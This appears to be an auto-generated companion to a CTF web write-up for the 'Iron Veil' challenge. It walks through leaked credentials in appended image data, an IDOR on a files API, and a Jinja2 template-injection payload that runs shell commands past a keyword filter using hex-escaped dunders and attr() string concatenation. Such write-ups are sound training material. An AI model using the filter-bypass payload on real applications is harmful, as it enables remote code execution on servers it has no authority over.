# Iron Veil — rootriet.in (500 pts, web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E5CE25DE0AC8E86B`
> Repository: r3b0rnsh4d0ws/ctf-archive
> Original path: writeups/Rootriet/Web/rootriet_ironveil.md
> Source: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/Rootriet/Web/rootriet_ironveil.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** CTF Archive
**Difficulty:** 

## Description

Fictional defense contractor "Iron Veil Systems" with a public site + internal systems. A security incident forced a migration, but old assets still leak. Flag format lun4r{...}.

## Concept

Fictional defense contractor "Iron Veil Systems" with a public site + internal systems. A security incident forced a migration, but old assets still leak. Flag format lun4r{...}.

## Objective

Reproduce the documented solution for Iron Veil — rootriet.in (500 pts, web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Stage 3 — media appended data
- Stage 4 — IDOR + JWT hint
- Stage 9 — SSTI RCE (final)

## Tools

file

## Phases

### analysis: Stage 3 — media appended data

/archive/media/casefile_delta.png is a JPEG (magic ffd8ffe0) with appended plaintext: incident_log.txt is ROT13 → "Migration checksum validation was applied across all asset three sources" + "Verify checksum in migration headers and changelog notes" + audit trail at /api/v2/incident.

Documented artifact:
--- CASEFILE DELTA METADATA ---
user=operator_kessler
pass=0p3r@t0r_Kx9
note=verify checksum in migration headers and changelog
<REDACTED_FLAG>

### analysis: Stage 4 — IDOR + JWT hint

/api/v2/incident → references /api/v2/files?id=7. id=7 is IDOR-open:

**Expected:** {"jwt_implementation":"Tokens signed with HS256. Secret derived from organization name (lowercase).", "flag":"<REDACTED_FLAG>", ...}

### exploitation: Stage 9 — SSTI RCE (final)

/internal/preview renders Jinja2 templates. {{7*7}} → 49. Keyword filter blocks raw: globals, os., popen(, read(, flag. Bypasses: globals → attr("\x5f\x5fglobals\x5f\x5f") (hex dunder escapes) os. → ["os"] dict access on init.globals popen( → attr("p"~"o"~"pen") (string concat at render time) read( → attr("r"~"ead") flag keyword → shell glob cat /fla* Final payload: /flag.txt → <REDACTED_FLAG> (decoy). /root/flag.txt → <REDACTED_FLAG>. /entrypoint.sh

**Expected:** {{ (((cycler|attr("\x5f\x5finit\x5f\x5f")|attr("\x5f\x5fglobals\x5f\x5f"))["os"]|attr("p"~"o"~"pen"))("cat /root/fla*")|attr("r"~"ead"))() }}

## Lessons Learned

- Multi-stage chains: numbered decoys (1,2,3,4,6) teach each technique; the real flag is behind the last gate.
- Checksum = XOR of all file bytes; values hidden in response headers + HTML comments.
- Rotated credentials = old password + checksum concatenated.
- Flask/JWT secret = org name lowercase without spaces (ironveil), NOT the domain (ironveil-sys).
- Jinja2 SSTI keyword filters are substring-based → bypass with hex dunder escapes, dict access, attr() string concat, and shell globs for blocked words.
- Always check /entrypoint.sh / Dockerfile for flag deployment layout (decoy vs real paths).

## Source

- Repository: `r3b0rnsh4d0ws/ctf-archive`
- Path: `writeups/Rootriet/Web/rootriet_ironveil.md`
- Commit: `554b7511a5aaaa12143fbda0dd6c65a093ca81ad`
- URL: https://github.com/r3b0rnsh4d0ws/ctf-archive/blob/554b7511a5aaaa12143fbda0dd6c65a093ca81ad/writeups/Rootriet/Web/rootriet_ironveil.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
